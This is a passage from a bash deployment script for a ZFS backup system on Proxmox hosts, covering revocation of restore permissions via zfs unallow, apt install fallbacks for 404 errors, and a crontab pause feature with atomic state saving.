            _mf="$( record_load manifest "$_pm"; printf '%s\n%s\n' "${PEER_JOIN_ACCOUNT:-}" "${PEER_JOIN_GRANTED_DATASETS:-}" )"
            [ -n "$_a" ]  || _a="$(printf '%s\n' "$_mf" | sed -n 1p)"
            [ -n "$_ds" ] || _ds="$(printf '%s\n' "$_mf" | sed -n 2p)"
        fi
        # Known to be another account, or a scope on another pool: not an owner.
        [ -n "$_a" ] && [ "$_a" != "$acct" ] && continue
        [ -n "$_ds" ] && ! restore_grant_namespaces "$_ds" | grep_q -xF -- "$ns" && continue
        # Account or scope unknown and it may share this namespace (REV-170 R1, point 4):
        # not silently "not an owner" -- reported with '?', and the caller holds back.
        if [ -z "$_a" ] || [ -z "$_ds" ]; then printf '?%s\n' "$_l"; continue; fi
        printf '%s\n' "$_l"
    done
    return 0
}

do_deny_restore() {
    local label="$DENY_RESTORE_LABEL"
    [ "$(id -u)" -eq 0 ] || die "--deny-restore must run as root on this machine"
    restore_grant_label_ok "$label" \
        || die "--deny-restore='$label' is not a valid relationship label"
    restore_grant_lock "--deny-restore=$label"
    local gpath; gpath="$(restore_grant_path "$label")"
    local rpath; rpath="$(restore_revoke_path "$label")"
    if [ -f "$gpath" ]; then
        # THE DECLARATION GOES FIRST, THE FACTS STAY (REV-20261016-147): moved, not
        # unlinked, so the gate stops saying yes at once and a failed revocation can
        # be retried from the same record. Same filesystem, so the rename is atomic.
        mkdir -p "$RESTORE_REVOKE_DIR" || die "could not create $RESTORE_REVOKE_DIR"
        chown root:root "$RESTORE_REVOKE_DIR" 2>/dev/null || :
        chmod 0700 "$RESTORE_REVOKE_DIR" 2>/dev/null || :
        mv -f "$gpath" "$rpath" || die "could not move $gpath to $rpath -- nothing was revoked, the grant still stands"
        # The ACCOUNT the delegation was given to, written into the record now: the grant
        # file names the scope but not the account, and a retry must undo what was
        # delegated even if the pairing manifest is gone or changed by then.
        # REV-170 R2: only a LEGACY record (issued before RESTORE_GRANT_ACCOUNT) needs it.
        # A record that names its account keeps that one -- the manifest may since name
        # another account after an import or rejoin, and that account received nothing.
        local _rv_pm; _rv_pm="$(peer_manifest_path "$label")"
        if [ -r "$_rv_pm" ] && ! grep -q '^RESTORE_GRANT_ACCOUNT="..*"$' "$rpath" 2>/dev/null; then
            ( record_load manifest "$_rv_pm"
              [ -z "${PEER_JOIN_ACCOUNT:-}" ] || printf 'RESTORE_REVOKE_ACCOUNT="%s"\n' "$PEER_JOIN_ACCOUNT" ) >> "$rpath" \
                || warn "could not write the account into $rpath -- a retry will rely on the pairing manifest"
        fi
    elif [ -f "$rpath" ]; then
        log "a previous --deny-restore=$label did not finish revoking the delegation -- retrying from its record ($rpath)"
    elif [ -n "$(restore_grant_owned_pauses "$label")" ]; then
        # THE ALREADY-PUBLISHED PARTIAL STATE: before this record existed, a failed
        # revocation unlinked the grant and kept this grant's pauses. Their presence
        # says a revocation was attempted and not proven; the absence of the file
        # proves nothing. Retry from the manifest -- the same facts the grant came from.
        warn "no restore grant for '$label', but relationships paused by it are still paused -- an earlier --deny-restore did not prove the revocation. Revoking again from the pairing manifest before anything is resumed."
    else
        # A no-op success, deliberately: the state the operator asked for is the
        # state that exists. Making this an error would mean a second
        # `--deny-restore` after a lost acknowledgement reports a failure while
        # the machine is, in fact, exactly as safe as they wanted. Nothing paused
        # by this grant remains, so there is nothing to resume either.
        log "no restore grant for '$label' on this host -- nothing to take back"
        return 0
    fi
    local had=""
    [ -f "$rpath" ] && { had="$(restore_grant_read_modes "$rpath")" || had=""; }
    # The same two facts, from the same file and the same reader, so the revoke
    # undoes exactly what the grant did rather than a set typed a second time.
    local RESTORE_GRANT_ACCOUNT="" RESTORE_GRANT_DATASETS=""
    # THE RECORD FIRST: it says what was actually delegated (the scope written at grant
    # time, the account written at withdrawal). The manifest fills only what the record
    # does not carry -- a record from before the account line, or the legacy state.
    if [ -f "$rpath" ]; then
        # The account recorded when the grant was issued wins (REV-170 R2); the account
        # written at withdrawal serves only a legacy record that has none.
        RESTORE_GRANT_ACCOUNT="$(sed -n 's/^RESTORE_GRANT_ACCOUNT="\(.*\)"$/\1/p' "$rpath" 2>/dev/null | head -1)"
        [ -n "$RESTORE_GRANT_ACCOUNT" ] \
            || RESTORE_GRANT_ACCOUNT="$(sed -n 's/^RESTORE_REVOKE_ACCOUNT="\(.*\)"$/\1/p' "$rpath" 2>/dev/null | head -1)"
        RESTORE_GRANT_DATASETS="$(sed -n 's/^RESTORE_GRANT_DATASETS="\(.*\)"$/\1/p' "$rpath" 2>/dev/null | head -1)"
    fi
    local _pm; _pm="$(peer_manifest_path "$label")"
    if [ -r "$_pm" ] && { [ -z "$RESTORE_GRANT_ACCOUNT" ] || [ -z "$RESTORE_GRANT_DATASETS" ]; }; then
        record_load manifest "$_pm"
        [ -n "$RESTORE_GRANT_ACCOUNT" ] || RESTORE_GRANT_ACCOUNT="${PEER_JOIN_ACCOUNT:-}"
        [ -n "$RESTORE_GRANT_DATASETS" ] || RESTORE_GRANT_DATASETS="${PEER_JOIN_GRANTED_DATASETS:-}"
    fi
    # P10: what was mounted when the grant was issued -- from the revocation record.
    local _rd_mounted=""
    [ -f "$rpath" ] && _rd_mounted="$(sed -n 's/^RESTORE_GRANT_MOUNTED="\(.*\)"$/\1/p' "$rpath" 2>/dev/null | head -1)"
    # Both halves, and the delegation first: while it is still delegated the
    # account CAN act, so removing that is the half that actually closes the
    # window. The file is the declaration; the allow is the capability.
    # _rd_open: the delegation may still stand. A dataset that no longer exists
    # carries no delegation, so its failed unallow does not count.
    local _rd_ds _rd_open=0 _rd_scope_open=0 _rd_nofacts=0
    if [ -n "${RESTORE_GRANT_DATASETS:-}" ] && [ -n "${RESTORE_GRANT_ACCOUNT:-}" ]; then
        for _rd_ds in $RESTORE_GRANT_DATASETS; do
            if ! zfs unallow -u "$RESTORE_GRANT_ACCOUNT" "$RESTORE_ZFS_PERMS" -- "$_rd_ds" 2>/dev/null; then
                warn "could not revoke ($RESTORE_ZFS_PERMS) from '$RESTORE_GRANT_ACCOUNT' on '$_rd_ds' -- check 'zfs allow $_rd_ds'"
                zfs list -H -o name -- "$_rd_ds" >/dev/null 2>&1 && { _rd_open=1; _rd_scope_open=1; }
            fi
        done
        # Said only when it is true: a success line next to a failed unallow would
        # tell the operator the capability is gone (REV-20261016-147, criterion 2).
        [ "$_rd_scope_open" -eq 1 ] || log "  revoked:      $RESTORE_ZFS_PERMS from '$RESTORE_GRANT_ACCOUNT'"
        # The restore namespace goes back with the rest; the namespace itself and
        # whatever was recovered into it stay (restore_grant_namespace_delegate).
        local _rd_others
        for _rd_ds in $(restore_grant_namespaces "$RESTORE_GRANT_DATASETS"); do
            zfs list -H -o name -- "$_rd_ds" >/dev/null 2>&1 || continue
            # REV-20261023-170: the last owner takes it back; while another grant of
            # the same account still needs this namespace, the delegation stays.
            _rd_others="$(restore_ns_other_owners "$label" "$RESTORE_GRANT_ACCOUNT" "$_rd_ds" | tr '\n' ' ' | sed 's/ $//')"
            case " $_rd_others " in *" ?"*)
                # Fail closed on ambiguity: the capability may still be in use, so it is
                # not removed -- and this withdrawal is NOT reported done; its record stays
                # pending and its writers stay paused until the unknown grant is resolved.
                warn "  pending:      $RESTORE_NS_PERMS for '$RESTORE_GRANT_ACCOUNT' on $_rd_ds NOT revoked -- grant(s) $(printf '%s' "$_rd_others" | tr ' ' '\n' | sed -n 's/^?//p' | tr '\n' ' ')record no account or scope, so it cannot be told whether they still need it. Withdraw them, or add RESTORE_GRANT_ACCOUNT/RESTORE_GRANT_DATASETS to their records, then run this again."
                _rd_open=1
                continue ;;
            esac
            if [ -n "$_rd_others" ]; then
                log "  kept:         $RESTORE_NS_PERMS for '$RESTORE_GRANT_ACCOUNT' on $_rd_ds -- still needed by grant(s): $_rd_others"
                continue
            fi
            if zfs unallow -u "$RESTORE_GRANT_ACCOUNT" "$RESTORE_NS_PERMS" -- "$_rd_ds" 2>/dev/null; then
                log "  revoked:      $RESTORE_NS_PERMS from '$RESTORE_GRANT_ACCOUNT' on $_rd_ds (its contents stay)"
            else
                warn "could not revoke ($RESTORE_NS_PERMS) from '$RESTORE_GRANT_ACCOUNT' on '$_rd_ds' -- check 'zfs allow $_rd_ds'"
                _rd_open=1
            fi
        done
    else
        warn "neither the revocation record nor the pairing manifest for '$label' says which account and datasets were delegated, so nothing could be revoked here. See 'zfs allow' on the relationship's datasets, remove the delegation manually (zfs unallow -u <account> ...), then resume what this grant paused: bash $_DEPLOY_DIR/zfs-backup.sh resume-writers $label"
        _rd_open=1
        _rd_nofacts=1
    fi

    # Mounting needs root, not the collector's delegation, so it does not wait on the
    # revocation's outcome: the data is the operator's either way.
    [ -z "$_rd_mounted" ] || restore_grant_remount "$_rd_mounted"
    # Root, like the mount: what came back raw gets its key again (restore_grant_rekey).
    [ -z "${RESTORE_GRANT_DATASETS:-}" ] || restore_grant_rekey "$RESTORE_GRANT_DATASETS"
    # AFTER the revocation, and only when it is known to have happened:
    # resuming this host's own jobs while the collector could still write
    # would reopen the overlap the pause closed.
    if [ "$_rd_open" -eq 1 ]; then
        log "restore grant for '$label' WITHDRAWN -- the collector is refused new restores (it permitted: ${had:-<unreadable>})"
        # With no facts at all a retry cannot succeed; the line above names the manual
        # way. Otherwise the same command is the way, once the cause is fixed.
        [ "$_rd_nofacts" -eq 1 ] \
            || warn "the delegation is NOT proven revoked, so the relationships this grant paused STAY PAUSED and the revocation stays pending. Fix what the lines above name, then run the same command again: $0 --deny-restore=$label"
        return 1
    fi
    log "restore grant for '$label' TAKEN BACK (it permitted: ${had:-<unreadable>})"
    log "  the collector for '$label' can no longer write onto this machine."
    rm -f "$rpath" || warn "could not remove the revocation record $rpath -- it is finished; remove it manually"
    restore_grant_resume_writers "$label"
    return 0
}

do_show_restore() {
    local label="$SHOW_RESTORE_LABEL"
    restore_grant_label_ok "$label" \
        || die "--show-restore='$label' is not a valid relationship label"
    local gpath; gpath="$(restore_grant_path "$label")"
    if [ ! -f "$gpath" ]; then
        echo "RESTORE_GRANT=none"
        echo "  no relationship '$label' may restore onto this machine."
        return 0
    fi
    local modes at by
    modes="$(restore_grant_read_modes "$gpath")" || modes=""
    at="$(sed -n 's/^RESTORE_GRANT_AT="\(.*\)"$/\1/p' "$gpath" 2>/dev/null | head -1)"
    by="$(sed -n 's/^RESTORE_GRANT_BY="\(.*\)"$/\1/p' "$gpath" 2>/dev/null | head -1)"
    echo "RESTORE_GRANT=present"
    echo "  relationship: $label"
    echo "  permits:      ${modes:-<unreadable>}"
    echo "  granted:      ${at:-unknown} by ${by:-unknown}"
    case " ${modes:-} " in
        *" replace "*)
            echo "  WARNING: this grant includes REPLACE -- the collector may destroy data here."
            echo "           It does not expire. Take it back with: $0 --deny-restore=$label" ;;
        *)  echo "  replace:      no" ;;
    esac
    return 0
}

# A GRANT IS A DECISION ABOUT PERMISSIONS, so it dispatches here, beside
# --pause, and not down among the host phases. That is the reviewer's F4 finding
# of 2026-08-26 -- `--commit-scope` answered a permission question and installed
# a capacity-check cron line on a production host on its way past -- applied
# ahead of the same thing happening again.
if [ "$ALLOW_RESTORE_GIVEN" -eq 1 ]; then
    do_allow_restore
    exit $?
fi
if [ "$DENY_RESTORE_GIVEN" -eq 1 ]; then
    do_deny_restore
    exit $?
fi
if [ "$SHOW_RESTORE_GIVEN" -eq 1 ]; then
    do_show_restore
    exit $?
fi

# The recorded grant list applies to a DIRECT run too, not only to the hourly
# self-update. PR #292 taught update-control.sh to read grant-datasets and pass
# it back as --grant-datasets=; a bare `bash deploy.sh` typed at the console --
# every lab and every fix from a shell -- still fell through to the hardcoded
# Proxmox default and died in Phase 8g on a host whose pool is not rpool
# (measured on pve9, 2026-09-03, with a correct grant-datasets = hdd on disk).
# An explicit --grant-datasets still wins; an absent or empty file changes
# nothing. Placed above the root gate so the choice is visible without root.
apply_recorded_grant_datasets() {
    [ "$BACKUP_USER_DATASETS_GIVEN" -eq 0 ] || return 0
    [ -s "$GRANT_DATASETS_FILE" ] || return 0
    local recorded
    recorded=$(read_state_file "$GRANT_DATASETS_FILE") || return 0
    [ -n "$recorded" ] || return 0
    BACKUP_USER_DATASETS="$recorded"
    # First install, 2026-11-04: on a collector whose copies land in hdd, this line
    # read as the copies' grant on the wrong pool. It is the delegated account's
    # right over THIS host's own datasets (Phase 8g); a copy's target is granted
    # per relationship (--pair --local-user, activate).
    log "grant-datasets: using the list recorded at $GRANT_DATASETS_FILE (${recorded}) -- this host's own datasets for the delegated account; a copy's target is granted per relationship. Pass --grant-datasets= to override"
}
apply_recorded_grant_datasets

# Placed ABOVE the global root gate on purpose. --show-restore only READS,
# and "is anything allowed to overwrite this machine?" is a question an
# operator must be able to ask without becoming root first. The two verbs
# that CHANGE a grant check for root themselves, and say why they need it --
# which the generic "run as root" below cannot.

[ "$(id -u)" -eq 0 ] || die "run as root"

[ "$CHECK_ONLY" -eq 1 ] && log "CHECK-ONLY mode: nothing will be installed or modified"

# On Proxmox, apt-get update commonly fails on the pve-enterprise repo (401,
# no subscription) even though the other repos succeed. Try a plain install
# first (works if package lists are already cached); only fall back to
# `apt-get update` (tolerating the enterprise-repo failure) if that doesn't
# work. Shared by every package we need below.
# APT_LAST_ERR: apt's own last "E:" line when every try failed -- check_dep's
# callers silence this function, and the reason belongs in their message.
# APT_FALLBACK: "PKG=VER" when the 404 retry is what installed it -- check_dep
# silences this function too, and lab 2026-11-05 showed the fallback unseen.
# #86 (lab 2026-12-03): install.sh --check runs this as --check-only, and its operator was
# told to run "without --check-only" -- a flag they never typed. install.sh names its own.
NOCHECK_HINT="${ZSA_NOCHECK_HINT:-without --check-only}"
APT_LAST_ERR=""
APT_FALLBACK=""
apt_install_with_fallback() {
    local pkg="$1" out pins="" new try
    APT_LAST_ERR=""; APT_FALLBACK=""
    apt-get install -y "$pkg" 2>/dev/null && return 0
    warn "plain install of $pkg failed, running apt-get update first (pve-enterprise 401 is expected/harmless here)"
    apt-get update || true
    apt-get install -y "$pkg" && return 0
    # A recommended package can fail alone -- measured on pve2 2026-10-26: mc pulled unzip,
    # whose security-repo URL was a 404, and the whole install failed. The package itself
    # does not need its recommendations.
    out=$(apt-get install -y --no-install-recommends "$pkg" 2>&1) && return 0
    printf '%s\n' "$out"
    # A 404 for the package itself (first install on Debian 11, 2026-11-04):
    # the lists named bullseye-security debs (git deb11u5, sudo deb11u4) that
    # security.debian.org no longer served, and the same package from the main
    # archive installed. Retries with the newest non-security version of the
    # package AND of every dependency apt names in a 404 (git alone left git-man
    # on the security archive, a Debian 11 source 2026-11-05), said out loud.
    for try in 1 2 3; do
        printf '%s' "$out" | grep_q '404' || break
        new=$(apt_main_archive_pins "$pkg" "$out" "$pins")
        [ "$new" != "$pins" ] || break
        pins="$new"
        warn "apt could not fetch $pkg (404 from the archive its package list names) -- trying $pins from the main archive"
        # $pins unquoted on purpose: one word per name=version
        out=$(apt-get install -y --no-install-recommends $pins 2>&1) && { APT_FALLBACK="$pins"; return 0; }
        printf '%s\n' "$out"
    done
    APT_LAST_ERR=$(printf '%s\n' "$out" | grep -E '^E: ' | tail -1)
    return 1
}

# apt_main_archive_pins <package> <apt output> [<pins so far>] -> "name=version ..."
#
# The pins so far, plus <package> and every package apt's output shows a 404
# for, each at its newest version outside the security archive. Pinning the
# named package alone is not enough: on a Debian 11 source (2026-11-05) git from the
# main archive still pulled git-man from the security archive -- a 404 again.
# A name with no such version stays out, and so does anything that is not a
# Debian package name or version: apt's output is data, and the pins go
# unquoted into apt-get (one word each). zfs-backup.sh carries the same function
# (a test compares the two).
apt_main_archive_pins() {
    local p="$1" o="$2" pins="${3:-}" q v
    for q in "$p" $(printf '%s\n' "$o" | sed -n 's#^E: Failed to fetch .*/\([^/_]*\)_[^/]*[[:space:]]404[[:space:]].*#\1#p' | sort -u); do
        case "$q" in ''|*[!a-z0-9.+-]*) continue ;; esac    # a Debian package name, nothing else
        case " $pins " in *" $q="*) continue ;; esac
        v=$(apt-cache madison "$q" 2>/dev/null | awk -F'|' '$3 !~ /security/ { gsub(/[[:space:]]/, "", $2); print $2; exit }')
        case "$v" in ''|*[!A-Za-z0-9.+~:-]*) continue ;; esac    # a Debian version, nothing else
        pins="${pins:+$pins }$q=$v"
    done
    printf '%s' "$pins"
}


# ==============================================================================
# --pause / --resume: stop every crontab this host manages, for a maintenance
# window where new snapshots are actively unwelcome (hardware work, a live
# migration off this host ahead of it) -- not merely inconvenient. An hour of
# untouched cron on a pvesr-replicated dataset hands pvesr's own
# `zfs send -Rpv | zfs recv -F` cycle a set of foreign snapshots to contend
# with exactly while it is trying to re-establish replication the other way.
#
# Goes through lib-cron.sh's own lock and read-back -- one more requester,
# not a bypass, so it cannot land between a concurrent gen-cron.sh/deploy.sh
# write.
#
# TWO shapes, because "stop the crontab" turned out to mean two different
# things depending on what else lives in it:
#
#   default (block mode)  -- do_pause_blocks_one/do_resume_blocks_one. Only
#     the body of blocks THIS PACKAGE owns (lib-cron.sh's `# BEGIN name` /
#     `# END name` markers -- currently zfs-backup-host, zfs-backup-managed)
#     is commented out, in place, inside the live crontab. A human's own
#     cron lines in the same crontab are never touched, so this is the safe
#     default when the box also runs things we do not own.
#   --fullcron (whole-crontab mode) -- do_pause_one/do_resume_one, unchanged
#     from the first version of this feature. Saves the ENTIRE crontab to
#     $PAUSE_STATE_DIR and replaces it with one placeholder line. Useful when
#     the operator wants NOTHING running for that user, managed or not, but
#     it is destructive to anything unmanaged living in the same crontab for
#     the duration of the window -- hence opt-in, not the default.
#
# The saved state for --fullcron is a plain copy of the crontab exactly as it
# was, not a synthetic reconstruction, so --resume cannot drift from what a
# human would have restored by hand. Block mode needs no such external copy:
# the paused body IS the resume state, sitting right there in the crontab,
# between its own markers.
# ==============================================================================
PAUSE_STATE_DIR="${PAUSE_STATE_DIR:-/root/.zfs-snapshot-all-pause-state}"
# Marker text is now canonically defined in lib-cron.sh (CRON_PAUSE_*), so
# every ordinary crontab writer -- not just deploy.sh -- can recognise a
# paused shape and refuse to silently undo it (REV-20260803-036 F5). Aliased
# here under this file's existing names so nothing below needs to change.
#
# Block mode's in-place markers. The header is detected by prefix only (the
# timestamp after it varies), and is not itself a `# BEGIN`/`# END` line, so
# cron_body_valid never rejects it. The per-line prefix has no space after
# the `#` on purpose: prepending it to ANY existing line -- blank, already a
# `#comment`, or a live cron line -- always yields one valid comment line,
# and stripping the exact same prefix back off is the entire resume logic.
# No cron syntax is ever parsed either way.
PAUSE_MARKER="$CRON_PAUSE_MARKER"
PAUSE_BLOCK_MARKER="$CRON_PAUSE_BLOCK_MARKER"
PAUSE_LINE_PREFIX="$CRON_PAUSE_LINE_PREFIX"

# REV-20260803-036 F4: the ONLY block names --pause's default block mode will
# ever touch, regardless of what lib-cron.sh's marker grammar would otherwise
# accept elsewhere in the crontab. A syntactically valid `# BEGIN name` /
# `# END name` pair is not proof this package wrote it -- a human, an Ansible
# role, certbot, or another local tool can use the exact same shape. Add a
# name here, and ONLY here, the day a future block should become pauseable;
# nothing else may widen this list.
PAUSE_KNOWN_BLOCKS="zfs-backup-host zfs-backup-managed"

# Filter a newline-separated list of block names down to the ones --pause is
# actually allowed to touch (F4). Anything else -- a foreign block that merely
# matches lib-cron.sh's marker grammar -- passes through untouched.
pause_known_names() {   # <names, one per line, via $1>
    local n want
    for n in $1; do
        for want in $PAUSE_KNOWN_BLOCKS; do
            [ "$n" = "$want" ] && { printf '%s\n' "$n"; break; }
        done
    done
}

pause_state_path() { printf '%s/%s.saved' "$PAUSE_STATE_DIR" "$1"; }   # <user>
pause_placeholder_path() { printf '%s/%s.placeholder' "$PAUSE_STATE_DIR" "$1"; }   # <user>

# The same scan Phase 8 uses below to find an already-provisioned delegated
# account when none is named -- so --pause does not require remembering
# --backup-user for an account this run did not just create.
#
# The glob is overridable (default unchanged) so test/pause/run.sh can point
# it at a throwaway path with no matches instead of scanning this machine's
# REAL /home -- found 2026-08-03 running that suite directly on all four
# production hosts: every one of them has a real zfsbackup account, so
# section G's "no account found" scenario silently stopped being exercised
# there (a test-isolation gap, not a functional defect -- confirmed by a
# crontab -l diff that the suite's own crontab(1) stub was still the only
# thing touched).
PAUSE_ACCOUNT_SCAN_GLOB="${PAUSE_ACCOUNT_SCAN_GLOB:-/home/*/zfs-snapshot-all}"
detect_delegated_account() {
    local cand owner
    for cand in $PAUSE_ACCOUNT_SCAN_GLOB; do
        [ -d "$cand" ] || continue
        owner=$(stat -c %U "$(dirname "$cand")" 2>/dev/null) || continue
        id "$owner" >/dev/null 2>&1 && { printf '%s' "$owner"; return 0; }
    done
    return 1
}

# Which crontabs --pause touches: root, always, plus the delegated account --
# named with --backup-user, or detected the same way Phase 8 would. Printed
# one per line rather than returned as an array: this is read with a `while
# read` loop below, which is also what keeps a failure on one user from
# aborting the other.
pause_targets() {
    printf 'root\n'
    local acct="$BACKUP_USER"
    if [ -z "$acct" ]; then acct=$(detect_delegated_account) || true; fi
    if [ -n "$acct" ]; then
        printf '%s\n' "$acct"
    else
        warn "no delegated account found or given (--backup-user=NAME) -- only root's crontab will be paused. If this host has one, name it explicitly."
    fi
}

# --fullcron variant: replaces the WHOLE crontab, see do_pause_blocks_one
# above for the default that touches only our own managed blocks.
#
# REV-20260803-036 F1: the resume copy must be DURABLE before the live
# crontab is touched, never the other way round. The old order wrote the
# placeholder first and only afterward tried to save the original -- an
# unchecked mkdir/mv failure, or a process death in between, blanked the
# crontab with no way back. Here the pre-pause crontab (and the exact
# placeholder text, F3) are written to a temp file INSIDE $PAUSE_STATE_DIR,
# fsync'd, and atomically renamed into place FIRST; only once that has
# succeeded does the live crontab get replaced. A failure at any step before
# the crontab write leaves the crontab byte-identical and returns non-zero. A
# failure of the crontab write itself rolls the just-committed state back off
# disk, so a failed pause never reports (or leaves behind) a claim that the
# user is paused.
do_pause_one() {   # <user>  -> 0 paused, 1 already paused or failed
    local user="$1" state; state=$(pause_state_path "$user")
    local ph_state; ph_state=$(pause_placeholder_path "$user")
    if [ -e "$state" ]; then
        warn "$user: already paused (saved $(stat -c '%y' "$state" 2>/dev/null | cut -d. -f1)) -- run --resume first if you want to re-pause cleanly"
        return 1
    fi
    cron_lock_acquire "$user" || { warn "$user: $CRON_ERR"; return 1; }
    local cur; cur=$(mktemp) || { warn "$user: mktemp failed"; cron_lock_release "$user"; return 1; }
    if ! cron_read "$user" "$cur"; then
        warn "$user: $CRON_ERR"; rm -f "$cur"; cron_lock_release "$user"; return 1
    fi

    mkdir -p "$PAUSE_STATE_DIR" 2>/dev/null
    chmod 700 "$PAUSE_STATE_DIR" 2>/dev/null
    if [ ! -d "$PAUSE_STATE_DIR" ] || [ ! -w "$PAUSE_STATE_DIR" ]; then
        warn "$user: could not create or write to the pause-state directory $PAUSE_STATE_DIR -- crontab left untouched"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    if [ -L "$state" ] || [ -L "$ph_state" ]; then
        warn "$user: $state or $ph_state is a symlink -- refusing to write through it, crontab left untouched"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi

    local placeholder_text
    placeholder_text=$(printf '%s by deploy.sh --pause at %s -- run: deploy.sh --resume' \
        "$PAUSE_MARKER" "$(date '+%Y-%m-%d %H:%M:%S %Z')")
    local tmp_state tmp_ph
    tmp_state=$(mktemp "$PAUSE_STATE_DIR/.${user}.saved.XXXXXX" 2>/dev/null) || {
        warn "$user: mktemp in $PAUSE_STATE_DIR failed -- crontab left untouched"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    }
    tmp_ph=$(mktemp "$PAUSE_STATE_DIR/.${user}.placeholder.XXXXXX" 2>/dev/null) || {
        warn "$user: mktemp in $PAUSE_STATE_DIR failed -- crontab left untouched"
        rm -f "$cur" "$tmp_state"; cron_lock_release "$user"; return 1
    }
    cp "$cur" "$tmp_state" 2>/dev/null
    printf '%s\n' "$placeholder_text" > "$tmp_ph"
    chmod 600 "$tmp_state" "$tmp_ph" 2>/dev/null
    # Best-effort durability: per-file fsync where coreutils supports it (8.24+),
    # falling back to a full sync(2) otherwise. Neither is load-bearing for
    # correctness -- the atomic rename below is -- but a crash right after
    # the rename should not lose data still sitting in the page cache.
    sync "$tmp_state" 2>/dev/null || sync
    sync "$tmp_ph" 2>/dev/null || sync
    if ! cmp -s "$cur" "$tmp_state"; then
        warn "$user: could not durably save the pre-pause crontab -- crontab left untouched"
        rm -f "$cur" "$tmp_state" "$tmp_ph"; cron_lock_release "$user"; return 1
    fi
    if ! mv -f "$tmp_state" "$state" || ! mv -f "$tmp_ph" "$ph_state"; then
        warn "$user: could not commit the saved pause state -- crontab left untouched"
        rm -f "$cur" "$tmp_state" "$tmp_ph" "$state" "$ph_state"; cron_lock_release "$user"; return 1
    fi
    sync "$PAUSE_STATE_DIR" 2>/dev/null || sync

    local placeholder; placeholder=$(mktemp) || {
        warn "$user: mktemp failed -- rolling back the just-saved pause state, nothing paused"
        rm -f "$state" "$ph_state" "$cur"; cron_lock_release "$user"; return 1
    }
    printf '%s\n' "$placeholder_text" > "$placeholder"
    if ! cron_write "$user" "$placeholder"; then
        warn "$user: $CRON_ERR -- rolling back the just-saved pause state; nothing is marked paused. If the crontab now holds partial content from the failed write, check it manually"
        rm -f "$state" "$ph_state" "$cur" "$placeholder"; cron_lock_release "$user"; return 1
    fi
    rm -f "$cur" "$placeholder"
    cron_lock_release "$user"
    log "$user: crontab paused, saved to $state"
    return 0
}

# Every `# BEGIN name` structurally present in the crontab -- NOT proof of
# ownership. REV-20260803-036 F4: a human, an Ansible role, certbot, or any
# other local tool can legally use the exact same `# BEGIN name`/`# END name`
# shape lib-cron.sh's grammar accepts; "syntactically looks like a block" is
# not evidence this package wrote it. Callers that need to know which of
# these names --pause may actually touch must filter this output through
# pause_known_names().
cron_block_names_present() {   # <file>
    grep -oE '^# BEGIN [A-Za-z0-9._-]+' "$1" | awk '{print $3}' | sort -u
}

# Pause every non-empty, not-already-paused managed block in <user>'s
# crontab -- in ONE crontab write. -> 0 at least one block paused, 1 nothing
# paused/error
#
# REV-20260803-036 F2: the old version called cron_block_install_impl once
# PER BLOCK, so a later block's failure returned non-zero after an earlier
# block had already been committed live -- a partial pause reporting success
# is worse than no pause at all, because the operator believes the whole
# workload stopped. Here every block's new shape is RENDERED locally
# (cron_block_render, which never touches the live crontab) into one scratch
# file, and the live crontab is replaced exactly once, at the end, through
# cron_replace_all_impl. Any failure before that point -- a malformed block,
# a mktemp failure, a render failure -- aborts with the live crontab still
# completely untouched. There is no partial-success state to roll back
# because nothing was written until the single commit.
do_pause_blocks_one() {   # <user>
    local user="$1"
    cron_lock_acquire "$user" || { warn "$user: $CRON_ERR"; return 1; }
    local cur; cur=$(mktemp) || { warn "$user: mktemp failed"; cron_lock_release "$user"; return 1; }
    if ! cron_read "$user" "$cur"; then
        warn "$user: $CRON_ERR"; rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    if ! cron_markers_valid "$cur"; then
        warn "$user: crontab markers are malformed ($CRON_ERR) -- refusing to pause, resolve manually"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    local names; names=$(pause_known_names "$(cron_block_names_present "$cur")")
    if [ -z "$names" ]; then
        rm -f "$cur"; cron_lock_release "$user"
        warn "$user: no managed blocks found -- nothing to pause (use --fullcron if this crontab has unmanaged jobs you also want stopped)"
        return 1
    fi
    local name count=0 first body newbody staged
    for name in $names; do
        if ! cron_block_locate "$cur" "$name"; then
            warn "$user/$name: $CRON_ERR"; rm -f "$cur"; cron_lock_release "$user"; return 1
        fi
        if [ "$CRON_B" -eq 0 ] || [ "$CRON_E" -le $((CRON_B + 1)) ]; then
            log "$user/$name: block is empty, nothing to pause"
            continue
        fi
        first=$(sed -n "$((CRON_B + 1))p" "$cur")
        case "$first" in
            "$PAUSE_BLOCK_MARKER"*)
                warn "$user/$name: already paused -- run --resume first if you want to re-pause cleanly"
                continue ;;
        esac
        body=$(mktemp) || { warn "$user/$name: mktemp failed"; rm -f "$cur"; cron_lock_release "$user"; return 1; }
        sed -n "$((CRON_B + 1)),$((CRON_E - 1))p" "$cur" > "$body"
        newbody=$(mktemp) || { rm -f "$body" "$cur"; warn "$user/$name: mktemp failed"; cron_lock_release "$user"; return 1; }
        {
            printf '%s by deploy.sh --pause at %s -- run: deploy.sh --resume\n' \
                "$PAUSE_BLOCK_MARKER" "$(date '+%Y-%m-%d %H:%M:%S %Z')"
            while IFS= read -r l; do printf '%s%s\n' "$PAUSE_LINE_PREFIX" "$l"; done < "$body"
        } > "$newbody"
        # No cron_body_valid check needed here (unlike the resume side below):
        # every line is either the fixed header or carries $PAUSE_LINE_PREFIX,
        # neither of which can ever match '^# (BEGIN|END) '.
        staged=$(mktemp) || { rm -f "$body" "$newbody" "$cur"; warn "$user/$name: mktemp failed"; cron_lock_release "$user"; return 1; }
        if ! cron_block_render "$cur" "$name" "$newbody" "$staged" ""; then
            warn "$user/$name: could not stage pause: $CRON_ERR"
            rm -f "$body" "$newbody" "$staged" "$cur"; cron_lock_release "$user"; return 1
        fi
        log "$user/$name: staged for pause ($(wc -l < "$body" | tr -d ' ') line(s) to comment out)"
        rm -f "$body" "$newbody" "$cur"
        cur="$staged"
        count=$((count + 1))
    done
    if [ "$count" -eq 0 ]; then
        rm -f "$cur"; cron_lock_release "$user"
        warn "$user: nothing to pause (every managed block is already paused or empty)"
        return 1
    fi
    if ! cron_replace_all_impl "$user" "$cur"; then
        warn "$user: could not commit the pause: $CRON_ERR"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    rm -f "$cur"
    cron_lock_release "$user"
    log "$user: paused ($count block(s))"
    return 0
}


do_pause() {
    local user rc=0
    while IFS= read -r user; do
        [ -n "$user" ] || continue
